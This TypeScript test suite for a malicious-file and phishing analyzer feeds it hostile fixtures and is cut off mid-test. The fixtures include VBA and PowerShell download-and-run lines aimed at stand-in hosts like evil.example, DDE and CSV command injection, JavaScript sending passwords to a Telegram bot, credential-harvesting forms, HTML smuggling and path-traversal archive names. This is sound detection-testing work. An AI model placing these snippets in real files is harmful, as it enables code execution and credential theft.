import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { gzipSync } from 'node:zlib';
import { analyzeContent } from '../shared/fileContent/analyze';
import { decompressOvba, parseVbaDir } from '../shared/fileContent/ovba';
import { parseCfb } from '../shared/fileContent/cfb';
import { LIMITS } from '../shared/fileContent/limits';
import { nameHazards, safeName } from '../shared/fileContent/names';
import { pdfStreamText } from '../shared/fileContent/extract/pdf';
import { rtfToText } from '../shared/fileContent/extract/rtf';
import { detectLanguage } from '../shared/phishing/language';
import { cfb, crc32, doc, docx, enc, findingBy, hasTitle, ole1, ovbaCompress, ovbaCompressLz, pdf, PE_STUB, pptx, rtf, run, titles, vbaProject, xlsx, zip } from './contentFixtures';

const detectLanguageForTest = (t: string) => detectLanguage(t).code;
const html = (body: string) => `<!doctype html><html><head><title>t</title></head><body>${body}</body></html>`;

describe('containers', () => {
  it('reads OOXML text, comments-style parts and relationships, and lists the package tree', async () => {
    const r = await run(docx({ paragraphs: ['Quarterly report', 'Second paragraph'], rels: [{ type: 'hyperlink', target: 'https://example.org/page', external: true }] }), 'report.docx');
    assert.equal(r.kind, 'ooxml');
    assert.match(r.excerpt, /Quarterly report/);
    assert.ok(r.entries.some((e) => /word\/document\.xml/.test(e.path)));
    assert.ok(r.urls.some((u) => u.url.startsWith('https://example.org/page') && u.sources.some((s) => s.kind === 'hyperlink')));
  });
  it('does not treat namespace identifiers as URLs', async () => {
    const r = await run(docx({}), 'a.docx');
    assert.equal(r.urls.length, 0);
  });
  it('extracts Excel shared strings, formulas, hidden and very hidden sheets, defined names', async () => {
    const r = await run(xlsx({ strings: ['Revenue'], formulas: ['SUM(A1:A9)', 'HYPERLINK("https://sheet.example/x","go")'], sheets: [{ name: 'A' }, { name: 'H', state: 'hidden' }, { name: 'V', state: 'veryHidden' }], definedNames: [{ name: '_xlnm.Auto_Open', value: 'Macro1!$A$1' }] }), 'b.xlsx');
    assert.match(r.excerpt, /Revenue/);
    assert.ok(hasTitle(r, /Very hidden sheet/));
    assert.ok(hasTitle(r, /^Hidden sheet/));
    assert.ok(hasTitle(r, /Macro runs automatically/));
    assert.ok(r.urls.some((u) => u.url.startsWith('https://sheet.example/x')));
  });
  it('reads PowerPoint slide text', async () => {
    const r = await run(pptx(['Welcome slide', 'Agenda']), 'c.pptx');
    assert.match(r.excerpt, /Welcome slide/);
    assert.match(r.excerpt, /Agenda/);
  });
  it('reads ODF content, links and scripts', async () => {
    const z = zip([{ name: 'mimetype', data: 'application/vnd.oasis.opendocument.text', store: true }, { name: 'META-INF/manifest.xml', data: '<m/>' }, { name: 'content.xml', data: '<office:document-content><text:p>Odf body</text:p><text:a xlink:href="https://odf.example/l">x</text:a></office:document-content>' }, { name: 'Basic/Standard/Module1.xml', data: '<script:module>Sub Main\nEnd Sub</script:module>' }]);
    const r = await run(z, 'd.odt');
    assert.equal(r.kind, 'odf');
    assert.match(r.excerpt, /Odf body/);
    assert.ok(r.urls.some((u) => u.url.startsWith('https://odf.example/l')));
    assert.ok(hasTitle(r, /OpenDocument file contains scripts/));
  });
  it('flags a JAR with a Main-Class as an executable container', async () => {
    const r = await run(zip([{ name: 'META-INF/MANIFEST.MF', data: 'Manifest-Version: 1.0\r\nMain-Class: Evil\r\n' }, { name: 'Evil.class', data: PE_STUB }]), 'x.jar');
    assert.equal(r.kind, 'jar');
    assert.ok(r.entries[0].flags.includes('executable'));
  });
  it('opens nested archives recursively, hashing every extracted file and flagging payload types', async () => {
    const inner = zip([{ name: 'run.exe', data: PE_STUB }, { name: 'go.ps1', data: 'Write-Host hi' }, { name: 'a.lnk', data: new Uint8Array([0x4c, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]) }]);
    const r = await run(zip([{ name: 'inner.zip', data: inner }, { name: 'note.txt', data: 'hello' }]), 'outer.zip');
    assert.ok(r.entries.every((e) => e.status !== 'opened' && e.status !== 'listed' ? true : e.sha256 !== null || e.kind === 'file'));
    const exe = r.entries.find((e) => /run\.exe$/.test(e.path))!;
    assert.equal(exe.depth, 2);
    assert.ok(exe.flags.includes('executable'));
    assert.match(exe.sha256 ?? '', /^[0-9a-f]{64}$/);
    assert.ok(r.entries.find((e) => /go\.ps1$/.test(e.path))!.flags.includes('script'));
    assert.ok(r.entries.find((e) => /a\.lnk$/.test(e.path))!.flags.includes('shortcut'));
    assert.ok(r.embedded.some((x) => /run\.exe$/.test(x.entry)));
    assert.ok(hasTitle(r, /Archive contains an executable/));
    assert.ok(hasTitle(r, /shortcut/));
  });
  it('opens gzip and tar containers', async () => {
    const r = await run(gzipSync(enc('plain text inside gzip with https://gz.example/a')), 'note.txt.gz');
    assert.ok(r.entries.some((e) => e.path.endsWith('note.txt')));
    assert.ok(r.urls.some((u) => u.url.startsWith('https://gz.example/a')));
    const tar = new Uint8Array(1024 + 512);
    const name = enc('inside.txt'); tar.set(name, 0);
    tar.set(enc('0000644\0'), 100); tar.set(enc('00000000005\0'), 124); tar[156] = 48; tar.set(enc('ustar\0'), 257);
    tar.set(enc('        '), 148);
    let sum = 0; for (let i = 0; i < 512; i++) sum += tar[i];
    tar.set(enc(sum.toString(8).padStart(6, '0') + '\0 '), 148);
    tar.set(enc('hello'), 512);
    const t = await run(tar, 'a.tar');
    assert.equal(t.kind, 'tar');
    assert.ok(t.entries.some((e) => e.path.endsWith('inside.txt')));
  });
});

describe('OLE and macros', () => {
  it('parses a compound file with mini and regular streams', () => {
    const big = new Uint8Array(6000).fill(65);
    const c = parseCfb(cfb([{ path: 'a/small', data: enc('tiny') }, { path: 'big', data: big }]));
    assert.ok(!('error' in c));
    if ('error' in c) return;
    assert.deepEqual(Array.from(c.read(c.entries.find((e) => e.path === 'a/small')!)!), Array.from(enc('tiny')));
    assert.equal(c.read(c.entries.find((e) => e.path === 'big')!)!.length, 6000);
  });
  it('rejects non-OLE bytes and tolerates a cyclic FAT', () => {
    assert.ok('error' in parseCfb(enc('not ole')));
    const bad = cfb([{ path: 'x', data: enc('y') }]);
    bad.set([1, 0, 0, 0], 512 + 0); // FAT entry 0 points at sector 1: whatever happens, no hang or throw
    assert.doesNotThrow(() => parseCfb(bad));
  });
  it('round-trips MS-OVBA compression of source and the dir stream', () => {
    const src = enc('Sub AutoOpen()\r\n  MsgBox "hi"\r\nEnd Sub\r\n'.repeat(80));
    assert.deepEqual(Array.from(decompressOvba(ovbaCompress(src))!), Array.from(src));
    const dir = decompressOvba(vbaProject([{ name: 'Mod1', code: 'x' }]).find((s) => s.path === 'VBA/dir')!.data)!;
    assert.deepEqual(parseVbaDir(dir).map((m) => m.name), ['Mod1']);
  });
  it('decompresses copy tokens produced by an independent spec-style compressor', () => {
    const src = enc(('Attribute VB_Name = "Module1"\r\nSub AutoOpen()\r\n  Dim a As String\r\n  a = "aaaaaaaaaaaaaaaaaaaa"\r\nEnd Sub\r\n').repeat(40) + 'tail-bytes-that-do-not-repeat-0123456789');
    const packed = ovbaCompressLz(src);
    assert.ok(packed.length < src.length / 3, 'the compressor must actually emit copy tokens');
    assert.deepEqual(Array.from(decompressOvba(packed)!), Array.from(src));
  });
  it('reads macro source from a .doc, flags auto-run, and reports execution traits', async () => {
    const r = await run(doc('Please enable content', [{ name: 'ThisDocument', code: 'Sub AutoOpen()\r\n  Dim s: Set s = CreateObject("WScript.Shell")\r\n  s.Run "cmd /c calc"\r\nEnd Sub\r\n' }]), 'invoice-2024.doc');
    assert.match(r.excerpt, /CreateObject\("WScript\.Shell"\)/);
    assert.ok(hasTitle(r, /Contains a VBA macro project/));
    assert.ok(hasTitle(r, /Macro runs automatically/));
    assert.ok(hasTitle(r, /Macro or script starts programs/));
    assert.ok(hasTitle(r, /Tells the reader to enable editing or content/));
  });
  it('reads macros inside a docm (vbaProject.bin nested in the package) and flags the macro document', async () => {
    const bin = cfb(vbaProject([{ name: 'Module1', code: 'Sub Document_Open()\r\n URLDownloadToFileA 0, "http://evil.example/p.exe", "c:\\\\p.exe", 0, 0\r\n Shell "c:\\\\p.exe"\r\nEnd Sub' }]));
    const r = await run(docx({ extra: [{ name: 'word/vbaProject.bin', data: bin }] }), 'Invoice_8821.docm');
    assert.ok(hasTitle(r, /downloads and runs code/));
    assert.ok(hasTitle(r, /Macro runs automatically/));
    assert.ok(hasTitle(r, /named like an invoice/));
    assert.ok(r.entries[0].flags.includes('macro-document'));
    assert.ok(r.urls.some((u) => u.url.startsWith('http://evil.example/p.exe') && u.sources.some((s) => s.kind === 'macro')));
  });
  it('reads an OLE package and an executable hidden in an OLE stream', async () => {
    const r = await run(cfb([{ path: 'WordDocument', data: enc('doc'.padEnd(64)) }, { path: 'ObjectPool/1/\u0001Ole10Native', data: Uint8Array.from([0, 0, 0, 0, 2, 0, ...enc('a.exe\0'), ...enc('c:\\a.exe\0'), 0, 0, 3, 0, ...PE_STUB]) }]), 'x.doc');
    assert.ok(hasTitle(r, /Embedded package drops an executable or script|An object hides|Document embeds an executable/));
  });
});

describe('RTF', () => {
  it('flags equation objects and the executable hidden in objdata, with a hash for the extracted object', async () => {
    const r = await run(rtf({ objclass: 'Equation.3', objdata: ole1('Equation.3', PE_STUB) }), 'x.rtf');
    assert.ok(hasTitle(r, /Equation Editor object/));
    assert.ok(hasTitle(r, /object hides an executable/));
    assert.ok(r.entries.some((e) => /rtf-object-1\.bin$/.test(e.path) && e.flags.includes('executable') && e.sha256));
  });
  it('flags a remote template and field URLs, and reads the text', async () => {
    const r = await run(rtf({ template: 'http://tpl.example/evil.dotm', field: 'HYPERLINK "http://f.example/x"', text: 'Hello RTF reader' }), 'y.rtf');
    assert.ok(hasTitle(r, /Remote template injection/));
    assert.ok(r.urls.some((u) => u.url.startsWith('http://f.example/x')));
    assert.match(r.excerpt, /Hello RTF reader/);
    assert.equal(rtfToText('{\\rtf1 {\\fonttbl{\\f0 Arial;}}Hi\\par there}'), 'Hi\nthere');
  });
  it('a plain RTF letter is not flagged', async () => {
    const r = await run(rtf({ text: 'Dear customer, thank you for your order.' }), 'z.rtf');
    assert.ok(!r.findings.some((f) => f.severity !== 'info'));
  });
});

describe('PDF', () => {
  it('extracts text, link actions, submit-form targets, JavaScript and embedded files', async () => {
    const r = await run(pdf({ text: ['Statement of account', 'Balance due'], uris: ['https://pdf.example/pay'], submit: 'https://submit.example/p', fields: ['username', 'password'], js: 'app.alert(1)', embedded: PE_STUB }), 'a.pdf');
    assert.match(r.excerpt, /Statement of account/);
    assert.ok(r.urls.some((u) => u.url.startsWith('https://pdf.example/pay') && u.sources.some((s) => s.kind === 'pdf-action')));
    assert.ok(r.urls.some((u) => u.url.startsWith('https://submit.example/p') && u.sources.some((s) => s.kind === 'form-action')));
    assert.ok(hasTitle(r, /PDF form collects secrets/));
    assert.ok(r.entries.some((e) => /pdf-embedded-1/.test(e.path) && e.flags.includes('executable')));
    assert.match(r.excerpt, /app\.alert\(1\)/);
  });
  it('decodes TJ arrays and escapes in content streams', () => {
    assert.equal(pdfStreamText('BT [(Hel) 10 (lo) -400 (W\\(x\\))] TJ ET'), 'Hello W(x)');
  });
  it('a plain PDF with text and one https link is not flagged', async () => {
    const r = await run(pdf({ text: ['Meeting notes'], uris: ['https://example.org/agenda'] }), 'n.pdf');
    assert.ok(!r.findings.some((f) => f.severity !== 'info'));
  });
});

describe('HTML, SVG, scripts, text', () => {
  it('flags a credential form posting to another host and fingerprints sign-in kit markup', async () => {
    const r = await run(html('<form action="https://collect.example/post" method="post"><input name="loginfmt"><input type="password" name="passwd" id="i0118"><input id="i0116" name="x"><button id="idSIButton9">Sign in</button></form><script src="https://aadcdn.msauth.net/x.js"></script>'), 'Voicemail.html');
    const f = findingBy(r, /Form collects passwords/)!;
    assert.equal(f.severity, 'high');
    assert.match(JSON.stringify(f.evidence), /collect\[?\.\]?example/);
    assert.ok(hasTitle(r, /Microsoft sign-in page markup/));
    assert.ok(r.urls.some((u) => u.url.startsWith('https://collect.example/post') && u.sources.some((s) => s.kind === 'form-action')));
  });
  it('does not flag an ordinary contact form posting to its own host', async () => {
    const r = await run(`<html><head><link rel="canonical" href="https://shop.example/contact"></head><body><h1>Contact us</h1><form action="https://shop.example/contact" method="post"><input type="email" name="email"><input name="name"><textarea name="message"></textarea><button>Send</button></form><a href="https://shop.example/about">About</a></body></html>`, 'contact.html');
    assert.ok(!r.findings.some((f) => f.severity !== 'info'), JSON.stringify(titles(r)));
  });
  it('flags HTML smuggling and not a plain download link', async () => {
    const smug = await run(html(`<script>var b=atob("${'QUJD'.repeat(40)}");var blob=new Blob([b],{type:"application/octet-stream"});var a=document.createElement("a");a.href=URL.createObjectURL(blob);a.download="invoice.zip";a.click();</script>`), 's.html');
    assert.ok(hasTitle(smug, /HTML smuggling/));
    const plain = await run(html('<a href="/files/report.pdf" download>Download the report</a>'), 'p.html');
    assert.ok(!hasTitle(plain, /smuggling/));
  });
  it('flags JavaScript that sends typed credentials and a webhook exfil target', async () => {
    const r = await run(html('<script>document.getElementById("f").onsubmit=function(){var p=document.getElementById("password").value;fetch("https://api.telegram.org/bot123/sendMessage?text="+p)}</script>'), 'j.html');
    assert.ok(hasTitle(r, /reads field values and sends them out/));
    assert.ok(hasTitle(r, /data-collection service/));
    const benign = await run(html('<script>fetch("/api/stats").then(r=>r.json()).then(d=>{document.title=d.title})</script>'), 'b.html');
    assert.ok(!hasTitle(benign, /sends them out|data-collection/));
  });
  it('flags hidden iframes, meta refresh, data: HTML URIs; an ordinary framed video is not hidden', async () => {
    const r = await run(html(`<meta http-equiv="refresh" content="0;url=https://next.example/a"><iframe src="https://h.example/x" width="0" height="0"></iframe><a href="data:text/html;base64,${'PGgxPmhpPC9oMT4='.repeat(2)}">x</a>`), 'm.html');
    assert.ok(hasTitle(r, /Hidden iframe/));
    assert.ok(hasTitle(r, /meta refresh/));
    assert.ok(hasTitle(r, /data: URI/));
    const ok = await run(html('<iframe src="https://video.example/embed" width="560" height="315"></iframe>'), 'v.html');
    assert.ok(!hasTitle(ok, /Hidden iframe/));
  });
  it('flags script in SVG and links, and not a plain SVG', async () => {
    const r = await run('<svg xmlns="http://www.w3.org/2000/svg" onload="x()"><script>location="https://svg.example/go"</script><a href="https://svg.example/l"><text>Open</text></a></svg>', 'img.svg');
    assert.ok(hasTitle(r, /SVG contains script/));
    assert.ok(hasTitle(r, /SVG contains a link/));
    const plain = await run('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10"/></svg>', 'ok.svg');
    assert.equal(plain.findings.filter((f) => f.severity !== 'info').length, 0);
  });
  it('detects UTF-16 text, a BOM and CSV formula injection, and ignores ordinary CSV numbers', async () => {
    const utf16 = Uint8Array.from([0xff, 0xfe, ...Array.from('see http://u16.example/x', (c) => [c.charCodeAt(0), 0]).flat()]);
    const r = await run(utf16, 'n.txt');
    assert.ok(r.urls.some((u) => u.url.startsWith('http://u16.example/x')));
    const bad = await run('name,total\nA,"=cmd|\' /C calc\'!A0"\n', 'x.csv');
    assert.ok(hasTitle(bad, /CSV cell runs a command/));
    const ok = await run('name,delta,phone\nA,-5,+44 20 7946 0000\nB,=SUM(1;2),@home\n', 'ok.csv');
    assert.ok(!hasTitle(ok, /CSV cell/));
  });
  it('reads scripts, and flags encoded PowerShell and download-and-run; a benign script is quiet', async () => {
    const ps = await run('powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA\nIEX (New-Object Net.WebClient).DownloadString("http://ps.example/a.ps1")', 'a.ps1');
    assert.ok(hasTitle(ps, /PowerShell runs an encoded or downloaded command/));
    assert.ok(hasTitle(ps, /downloads and runs code|downloads from the internet/));
    assert.ok(ps.urls.some((u) => u.url.startsWith('http://ps.example/a.ps1') && u.sources.some((s) => s.kind === 'script')));
    const benign = await run('Write-Host "Backup complete"\nGet-ChildItem C:\\\\Users | Measure-Object', 'b.ps1');
    assert.equal(benign.findings.filter((f) => f.severity !== 'info').length, 0);
    const vbs = await run('Set sh = CreateObject("WScript.Shell")\nsh.Run "calc"', 'a.vbs');
    assert.ok(hasTitle(vbs, /starts programs/));
    const enc2 = await run('#@~^AAAA==abc', 'x.vbe');
    assert.ok(hasTitle(enc2, /Script Encoder/));
  });
  it('a JavaScript file using regex.exec is not an exec finding', async () => {
    const r = await run('const m = /a(b)/.exec("ab"); console.log(m)', 'lib.js');
    assert.equal(r.findings.filter((f) => f.severity !== 'info').length, 0);
  });
});

describe('rules: positive and benign', () => {
  it('DDE and INCLUDETEXT fields fire; a plain Word field does not', async () => {
    const r = await run(docx({ fields: ['DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"', 'INCLUDETEXT "http://inc.example/x.docx"'] }), 'd.docx');
    assert.ok(hasTitle(r, /DDE field or formula runs a command/));
    assert.ok(hasTitle(r, /Field pulls in remote content/));
    const ok = await run(docx({ fields: ['PAGE', 'TOC \\\\o "1-3"'] }), 'ok.docx');
    assert.equal(ok.findings.filter((f) => f.severity !== 'info').length, 0);
  });
  it('remote template, UNC target, linked OLE and altChunk', async () => {
    const r = await run(docx({ altChunk: true, rels: [{ type: 'attachedTemplate', target: 'https://t.example/x.dotm', external: true }, { type: 'oleObject', target: 'https://o.example/o', external: true }, { type: 'image', target: '\\\\\\\\leak.example\\\\share\\\\a.png', external: true }] }), 'r.docx');
    assert.ok(hasTitle(r, /Remote template injection/));
    assert.ok(hasTitle(r, /Linked OLE object/));
    assert.ok(hasTitle(r, /UNC or file: path/));
    assert.ok(hasTitle(r, /altChunk/));
  });
  it('an ordinary invoice document is not flagged as macro or lure', async () => {
    const r = await run(docx({ paragraphs: ['Invoice 1042', 'Item: Consulting, 10 hours', 'Total: 1,200.00 USD', 'Thank you for your business.'], rels: [{ type: 'hyperlink', target: 'https://example.org/terms', external: true }] }), 'invoice.docx');
    assert.equal(r.findings.filter((f) => f.severity !== 'info').length, 0, JSON.stringify(titles(r)));
  });
  it('a normal spreadsheet with formulas is not flagged', async () => {
    const r = await run(xlsx({ formulas: ['SUM(A1:A10)', 'VLOOKUP(A1,Sheet2!A:B,2,FALSE)', 'IF(B2>5,"yes","no")'], strings: ['Name', 'Amount'] }), 'budget.xlsx');
    assert.equal(r.findings.filter((f) => f.severity !== 'info').length, 0);
  });
  it('XLM macro sheet formulas that call EXEC are execution traits', async () => {
    const r = await run(xlsx({ macrosheet: ['EXEC("cmd /c calc")', 'HALT()'] }), 'x.xlsx');
    assert.ok(hasTitle(r, /Excel 4\.0 \(XLM\) macro sheet/));
    assert.ok(hasTitle(r, /starts programs/));
  });
  it('obfuscation: Chr chains and long blobs fire, ordinary string concatenation does not', async () => {
    const chr = 'x = ' + Array.from('http://a.example', (c) => `Chr(${c.charCodeAt(0)})`).join(' & ');
    const r = await run(doc('x', [{ name: 'M', code: `Sub A()\r\n${chr}\r\n y = "${'QUJDREVGR0hJSktM'.repeat(30)}"\r\nEnd Sub` }]), 'o.doc');
    assert.ok(hasTitle(r, /Obfuscated code/));
    assert.ok(r.urls.some((u) => u.url.startsWith('http://a.example') && u.sources.some((s) => s.decoded === 'char-codes')));
    const ok = await run(doc('x', [{ name: 'M', code: 'Sub A()\r\n msg = "Hello " & name & ", total " & total & "!"\r\n Range("A1").Font.Bold = True\r\nEnd Sub' }]), 'ok.doc');
    assert.ok(!hasTitle(ok, /Obfuscated/));
    assert.ok(!hasTitle(ok, /starts programs|downloads/));
  });
  it('archive with hostile entry names, duplicates and an encrypted entry', async () => {
    const r = await run(zip([{ name: '../../evil.txt', data: 'a' }, { name: 'C:\\\\abs.txt', data: 'b' }, { name: 'dup.txt', data: '1' }, { name: 'dup.txt', data: '2' }, { name: 'invoice\u202Egpj.exe', data: PE_STUB }, { name: 'secret.bin', data: 'zz', encrypted: true }]), 'h.zip');
    assert.ok(hasTitle(r, /bidirectional override/));
    assert.ok(hasTitle(r, /escape the extraction folder/));
    assert.ok(hasTitle(r, /Duplicate entry names/));
    assert.ok(hasTitle(r, /password-protected/));
    assert.ok(r.notOpened.some((n) => /encrypted/.test(n.reason)));
    assert.ok(r.entries.some((e) => /<U\+202E>/.test(e.path)), 'bidi override shown as a visible marker');
    assert.ok(!r.entries.some((e) => /\u202e/.test(e.path)));
  });
  it('a plain zip of documents is not flagged', async () => {
    const r = await run(zip([{ name: 'readme.txt', data: 'Hello' }, { name: 'data/notes.txt', data: 'Notes' }, { name: 'img/a.png', data: new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]) }]), 'ok.zip');
    assert.equal(r.findings.filter((f) => f.severity !== 'info').length, 0, JSON.stringify(titles(r)));
  });
  it('lure wording: a credential and urgency lure fires; a friendly newsletter does not', async () => {
    const lure = await run('URGENT: your account will be suspended in 24 hours. Verify your password now to avoid permanent closure. Sign in to confirm your identity immediately.', 'lure.txt');
    assert.ok(hasTitle(lure, /Wording typical of phishing/));
    const ok = await run('Hi team, lunch is at noon on Friday. The quarterly slides are in the shared folder. See you there.', 'ok.txt');
    assert.ok(!hasTitle(ok, /Wording typical of phishing/));
  });
  it('lure tricks: enable-editing with macros, archive passwords, scanned claims, QR hints', async () => {
    const bin = cfb(vbaProject([{ name: 'M', code: 'Sub A()\r\nEnd Sub' }]));
    const r = await run(docx({ paragraphs: ['This document is protected. Click Enable Editing, then Enable Content to view.', 'Scanned by Norton - virus free.', 'Archive password: Inv0ice24'], extra: [{ name: 'word/vbaProject.bin', data: bin }] }), 'x.docm');
    assert.equal(findingBy(r, /enable editing or content/)!.severity, 'high');
    assert.ok(hasTitle(r, /Gives a password for an archive/));
    assert.ok(hasTitle(r, /claims to be scanned or safe/));
    const q = await run(html('<img src="https://img.example/qr-code.png" alt="QR code"><a href="https://q.example/x">Scan</a>'), 'q.html');
    assert.ok(hasTitle(q, /QR-code lure hints/));
    assert.ok(hasTitle(q, /mostly an image/));
  });
  it('assurance text never lowers a score', async () => {
    const bad = 'Sub AutoOpen()\r\n Shell "cmd /c calc"\r\nEnd Sub';
    const a = await run(doc('hello', [{ name: 'M', code: bad }]), 'a.doc');
    const b = await run(doc('hello. Scanned by Norton and Microsoft Defender. Virus free, safe to open.', [{ name: 'M', code: bad }]), 'b.doc');
    const sev = (r: typeof a) => r.findings.filter((f) => f.severity === 'high').length;
    assert.ok(sev(b) >= sev(a));
    assert.ok(b.findings.length >= a.findings.length);
  });
  it('feeds extracted URLs through the Microsoft OAuth / device-code detection', async () => {
    const r = await run('Open https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=11111111-2222-3333-4444-555555555555&response_type=code&redirect_uri=https%3A%2F%2Fevil.example%2Fcb&scope=Mail.Read%20offline_access to continue. Or https://microsoft.com/devicelogin', 'note.txt');
    assert.ok(r.findings.some((f) => f.rule === 'oauth-ms'), JSON.stringify(titles(r)));
  });
  it('a rule that throws becomes a visible finding, not silence', async () => {
    const { runRules } = await import('../shared/fileContent/rules');
    const out = runRules({ name: 'x', fileKind: 'text', entries: [], facts: [], texts: [], urls: [], embedded: [], truncated: [], notOpened: [] }, [{ id: 'boom', title: 'Boom', run() { throw new Error('kaput'); } }]);
    assert.equal(out[0].severity, 'info');
    assert.match(out[0].title, /could not run/);
  });
});

describe('limits and hostility', () => {
  it('a zip bomb is not inflated past the ratio cap and is reported', async () => {
    const big = new Uint8Array(60 * 1024 * 1024); // 60 MB of zeros deflates to ~60 KB
    const r = await run(zip([{ name: 'bomb.bin', data: big }]), 'bomb.zip');
    assert.ok(hasTitle(r, /decompression bomb/));
    assert.ok(r.truncated.some((t) => t.limit === 'ratio' || t.limit === 'entry-bytes'));
    assert.ok(r.stats.bytesRead < 40 * 1024 * 1024);
    assert.equal(r.complete, false);
  });
  it('a lying header cannot make us inflate beyond the cap', async () => {
    const big = new Uint8Array(40 * 1024 * 1024);
    const z = zip([{ name: 'liar.bin', data: big, claimUsize: 10 }]);
    const r = await run(z, 'liar.zip');
    assert.ok(r.stats.bytesRead < 35 * 1024 * 1024);
    assert.ok(r.notOpened.length > 0);
  });
  it('too many entries are listed up to the cap and the cut is reported', async () => {
    const files = Array.from({ length: LIMITS.maxEntriesPerArchive + 50 }, (_, i) => ({ name: `f${i}.txt`, data: 'x', store: true }));
    const r = await run(zip(files), 'many.zip');
    assert.ok(r.entries.length <= LIMITS.maxEntriesPerArchive + 1);
    assert.ok(r.truncated.some((t) => t.limit === 'entries'));
  });
  it('deep nesting stops at the depth limit with a visible reason', async () => {
    let z: Uint8Array = zip([{ name: 'leaf.txt', data: 'leaf' }]);
    for (let i = 0; i < LIMITS.maxDepth + 2; i++) z = zip([{ name: `l${i}.zip`, data: z }]);
    const r = await run(z, 'deep.zip');
    assert.ok(r.truncated.some((t) => t.limit === 'depth'));
    assert.ok(r.notOpened.some((n) => /nesting depth/.test(n.reason)));
  });
  it('truncated and corrupt zips are not-opened steps, never silent', async () => {
    const z = zip([{ name: 'a.txt', data: 'hello world'.repeat(50) }]);
    const cut = await run(z.subarray(0, z.length - 30), 'cut.zip');
    assert.ok(cut.notOpened.length > 0 || cut.findings.some((f) => /damaged|not opened/i.test(f.title)));
    const garbage = z.slice(); garbage.fill(0xff, 40, 80);
    await assert.doesNotReject(run(garbage, 'g.zip'));
  });
  it('unsupported containers say why they were not opened', async () => {
    const rar = Uint8Array.from([0x52, 0x61, 0x72, 0x21, 0x1a, 0x07, 0x00, 0, 0, 0, 0, 0]);
    const r = await run(rar, 'a.rar');
    assert.ok(r.notOpened.some((n) => /not opened/.test(n.reason)));
  });
  it('a huge text blob is cut at the per-entry limit and reported', async () => {
    const r = await run('A'.repeat(LIMITS.maxTextPerEntry + 5000) + ' http://end.example/x', 'big.txt');
    assert.ok(r.truncated.some((t) => t.limit === 'text-entry' || t.limit === 'text-total'));
  });
  it('malformed XML parts and truncated PDFs do not throw', async () => {
    await assert.doesNotReject(run(zip([{ name: '[Content_Types].xml', data: '<Types' }, { name: 'word/document.xml', data: '<w:document><w:p><w:r><w:t>unclosed' }, { name: 'word/_rels/document.xml.rels', data: '<Relationships><Relationship Target="http://x.example" TargetMode="External"' }]), 'bad.docx'));
    await assert.doesNotReject(run(enc('%PDF-1.4\n1 0 obj\n<< /Filter /FlateDecode >>\nstream\nnot deflate data'), 'bad.pdf'));
  });
  it('regex-heavy hostile inputs finish quickly (no catastrophic backtracking)', async () => {
    const inputs = ['a'.repeat(300_000), '<'.repeat(200_000), '(' .repeat(100_000), 'Chr(65) & '.repeat(20_000), '"a"&'.repeat(30_000), 'http://' + 'a.'.repeat(60_000), 'powershell ' + '-e '.repeat(30_000), '<form><input type=password>'.repeat(5000), 'MZ' + 'This program'.repeat(10_000)];
    for (const body of inputs) {
      const t0 = performance.now();
      await run(body, 'h.html');
      await run(body, 'h.vbs');
      await run(body, 'h.txt');
      assert.ok(performance.now() - t0 < 8000, `slow on ${body.slice(0, 12)}: ${Math.round(performance.now() - t0)} ms`);
    }
  });
  it('the soft time limit stops the analysis and says so', async () => {
    let t = 0;
    const files = Array.from({ length: 50 }, (_, i) => ({ name: `f${i}.txt`, data: `text ${i}` }));
    const r = await analyzeContent(zip(files), 'slow.zip', { now: () => (t += 4000), maxMs: 10_000 });
    assert.ok(r.truncated.some((x) => x.limit === 'time'));
    assert.equal(r.complete, false);
  });
  it('cancellation rejects with an AbortError', async () => {
    const ac = new AbortController();
    ac.abort();
    await assert.rejects(analyzeContent(enc('x'), 'a.txt', { signal: ac.signal }), { name: 'AbortError' });
  });
  it('entry name helpers flag and escape hazards', () => {
    assert.deepEqual(nameHazards('../a\\b'), ['path-traversal', 'backslash']);
    assert.ok(nameHazards('/etc/passwd').includes('absolute-path'));
    assert.equal(safeName('a\u202Eb\u0001c'), 'a<U+202E>b<U+0001>c');
    assert.equal(crc32(enc('123456789')), 0xcbf43926);
  });
  it('the report carries no file bytes: only a capped excerpt of text', async () => {
    const secret = 'S3CR3T-PAYLOAD-MARKER ' + 'x'.repeat(50_000);
    const r = await run(secret, 'p.txt');
    const json = JSON.stringify(r);
    assert.ok(r.excerpt.length <= LIMITS.maxExcerpt + 300);
    assert.ok(json.length < 200_000);
  });
});

describe('wording in other languages is never silently clean', () => {
  const cyr = 'Уважаемый клиент, ваша учетная запись будет заблокирована в течение 24 часов. Подтвердите пароль немедленно по ссылке ниже, чтобы избежать закрытия аккаунта.';
  it('non-Latin text gets a visible "could not be analysed" finding and the report is marked partial', async () => {
    const r = await run(cyr, 'notice.txt');
    const f = findingBy(r, /Wording could not be analysed/);
    assert.ok(f, JSON.stringify(titles(r)));
    assert.equal(f!.severity, 'info');
    assert.match(f!.detail ?? '', /does NOT mean the content is clean/);
    assert.equal(r.complete, false);
  });
  it('CJK text is reported the same way', async () => {
    const r = await run('尊敬的客户，您的账户将在二十四小时内被冻结。请立即点击下面的链接验证您的密码，以避免账户被关闭。谢谢您的合作与理解。', 'zh.txt');
    assert.ok(hasTitle(r, /Wording could not be analysed/));
  });
  it('a Word document in another language says so too', async () => {
    const r = await run(docx({ paragraphs: [cyr] }), 'letter.docx');
    assert.ok(hasTitle(r, /Wording could not be analysed/));
  });
  it('non-ASCII UTF-8 text files are opened, not skipped as binary, and their URLs are found', async () => {
    const r = await run('Ссылка для входа: https://login.example/кабинет и еще немного текста, чтобы файл был достаточно длинным.', 'link.txt');
    assert.equal(r.kind, 'text');
    assert.ok(r.urls.some((u) => u.host === 'login.example'));
  });
  it('English is unaffected: no language notice, and the lure still fires', async () => {
    const r = await run('URGENT: your account will be suspended in 24 hours. Verify your password now to avoid permanent closure. Sign in to confirm your identity immediately.', 'en.txt');
    assert.ok(!hasTitle(r, /Wording could not be analysed/));
    assert.ok(hasTitle(r, /Wording typical of phishing/));
